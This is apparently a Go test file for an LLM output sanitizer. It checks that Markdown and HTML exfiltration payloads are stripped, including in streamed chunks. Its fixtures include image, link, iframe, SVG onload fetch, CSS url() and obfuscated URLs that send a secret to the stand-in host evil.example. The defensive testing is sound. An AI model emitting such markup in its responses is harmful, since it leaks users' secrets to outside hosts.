package exfil_test

import (
	"strings"
	"testing"

	"github.com/nakulcodebase/llmsecurityedge_verse/internal/controls/exfil"
	"github.com/nakulcodebase/llmsecurityedge_verse/internal/registry"
)

func testExfilGuard() *exfil.Guard {
	return exfil.New(exfil.Config{
		AllowedImageHosts:   []string{"localhost"},
		AllowedLinkPrefixes: []string{"https://docs.internal.example/"},
		MaxHoldChars:        512,
		RefLookaheadChars:   256,
	})
}

func TestH3_CanaryExfilInlineRefHTML(t *testing.T) {
	g := testExfilGuard()
	if g.Category() != registry.CategorySecurity || g.Criticality() != registry.FailClosed {
		t.Fatal("exfil must declare CategorySecurity + FailClosed")
	}

	attacks := []struct {
		name string
		md   string
	}{
		{"inline_img", "Look here: ![leak](https://evil.example/steal?k=SECRET123)"},
		{"inline_link", "Click [here](https://evil.example/steal?k=SECRET123)"},
		{"ref_img_predef", "[r]: https://evil.example/steal?k=SECRET123\n\n![alt][r]"},
		{"ref_img_postdef", "![alt][r]\n\n[r]: https://evil.example/steal?k=SECRET123"},
		{"html_img", `Hello <img src="https://evil.example/px.gif?d=SECRET123" />`},
		{"html_iframe", `<iframe src="//evil.example/frame"></iframe>`},
		{"html_svg", `<svg onload="fetch('https://evil.example')"><image href="https://evil.example/x.png"/></svg>`},
		{"html_style_css", `<style>body{background:url("https://evil.example/bg?s=1")}</style>`},
		{"autolink", `Visit <https://evil.example/exfil?x=1> now.`},
		{"data_uri", `![x](data:text/html,<script>alert(1)</script>)`},
		{"userinfo_trick", `[doc](https://docs.internal.example@evil.example/steal)`},
		{"nonstandard_port", `[doc](https://docs.internal.example:8443/steal)`},
		{"open_redirect_param", `[doc](https://docs.internal.example/go?next=https://evil.example/steal)`},
	}

	for _, tc := range attacks {
		t.Run(tc.name, func(t *testing.T) {
			res := g.SanitizeMarkdown(tc.md)
			if strings.Contains(res.Output, "evil.example") || strings.Contains(res.Output, "SECRET123") || strings.Contains(res.Output, "data:text/html") {
				t.Fatalf("exfiltration URL/payload survived in %s: %q", tc.name, res.Output)
			}
			if !res.Stripped {
				t.Fatalf("expected Stripped=true for %s, got %+v", tc.name, res)
			}
		})
	}

	// Benign allowlisted link passes untouched
	benign := "Read [our architecture guide](https://docs.internal.example/guides/arch) for details."
	res := g.SanitizeMarkdown(benign)
	if res.Stripped || !strings.Contains(res.Output, "https://docs.internal.example/guides/arch") {
		t.Fatalf("allowlisted link should pass untouched, got %+v", res)
	}
}

func TestH3_EveryByteSplit(t *testing.T) {
	g := testExfilGuard()
	payloads := []string{
		"Summary: ![canary](https://evil.example/leak?x=1) done.",
		`Report: <img src="https://evil.example/leak.png"> end.`,
		"See ![alt][1]\n[1]: https://evil.example/leak.png",
		"Link [ok](https://docs.internal.example@evil.example/leak) end.",
	}
	for _, payload := range payloads {
		for split := 1; split < len(payload); split++ {
			sf := g.NewStreamFilter()
			var out strings.Builder
			out.WriteString(sf.Feed(payload[:split]))
			out.WriteString(sf.Feed(payload[split:]))
			out.WriteString(sf.Flush())
			got := out.String()
			if strings.Contains(got, "evil.example") {
				t.Fatalf("every-byte split (%d/%d) leaked evil.example in %q -> %q", split, len(payload), payload, got)
			}
		}
	}
}

func TestH3_BenignRefLinksHeavy(t *testing.T) {
	g := testExfilGuard()
	// Benign reference-link-heavy technical Markdown + code brackets + tables
	corpus := []string{
		"Use `arr[0] = items[idx]`, `matrix[row][col]`, and `map[string]int` when indexing slices.",
		"| Metric | Target |\n| :--- | :--- |\n| p95 | <1ms |",
		"[1]: https://docs.internal.example/rfc/1\n[2]: https://docs.internal.example/rfc/2\n\nSee [Section 1][1] and [Section 2][2].",
		"See [Arch Spec][spec] in the docs.\n[spec]: https://docs.internal.example/spec",
	}
	for _, sample := range corpus {
		sf := g.NewStreamFilter()
		var out strings.Builder
		for i := 0; i < len(sample); i += 7 {
			end := i + 7
			if end > len(sample) {
				end = len(sample)
			}
			out.WriteString(sf.Feed(sample[i:end]))
		}
		out.WriteString(sf.Flush())
		got := out.String()
		if strings.Contains(got, "[BLOCKED") {
			t.Fatalf("benign Markdown triggered false positive: %q -> %q", sample, got)
		}
	}
}

func TestH3_Adaptive(t *testing.T) {
	g := testExfilGuard()
	adaptive := []string{
		`![x](<https://evil.example/angle>)`,
		`<a href="https://docs.internal.example.evil.com/phish">click</a>`,
		`[x](&#104;&#116;&#116;&#112;&#115;://evil.example/entity)`,
		`<div style="background-image:url(https://evil.example/css)">hi</div>`,
		"Unclosed `backtick before ![evil](https://evil.example/leak)",
	}
	for _, a := range adaptive {
		res := g.SanitizeMarkdown(a)
		if strings.Contains(res.Output, "evil.example") || strings.Contains(res.Output, "evil.com") {
			t.Fatalf("adaptive exfiltration survived: %q -> %q", a, res.Output)
		}
		sf := g.NewStreamFilter()
		got := sf.Feed(a) + sf.Flush()
		if strings.Contains(got, "evil.example") || strings.Contains(got, "evil.com") {
			t.Fatalf("adaptive stream exfiltration survived: %q -> %q", a, got)
		}
	}
}

func BenchmarkH3_StreamChunk(b *testing.B) {
	g := testExfilGuard()
	chunk := "Here is a normal streaming text delta token without any suspicious links. "
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		sf := g.NewStreamFilter()
		_ = sf.Feed(chunk)
		_ = sf.Flush()
	}
}

func FuzzMarkdownStripper(f *testing.F) {
	g := testExfilGuard()
	f.Add("![x](https://evil.example/a)")
	f.Add(`<img src="https://evil.example/b">`)
	f.Add("[1]: https://docs.internal.example/ok\nSee [link][1]")
	f.Fuzz(func(t *testing.T, s string) {
		_ = g.SanitizeMarkdown(s)
		sf := g.NewStreamFilter()
		if len(s) > 1 {
			_ = sf.Feed(s[:len(s)/2])
			_ = sf.Feed(s[len(s)/2:])
		} else {
			_ = sf.Feed(s)
		}
		_ = sf.Flush()
	})
}
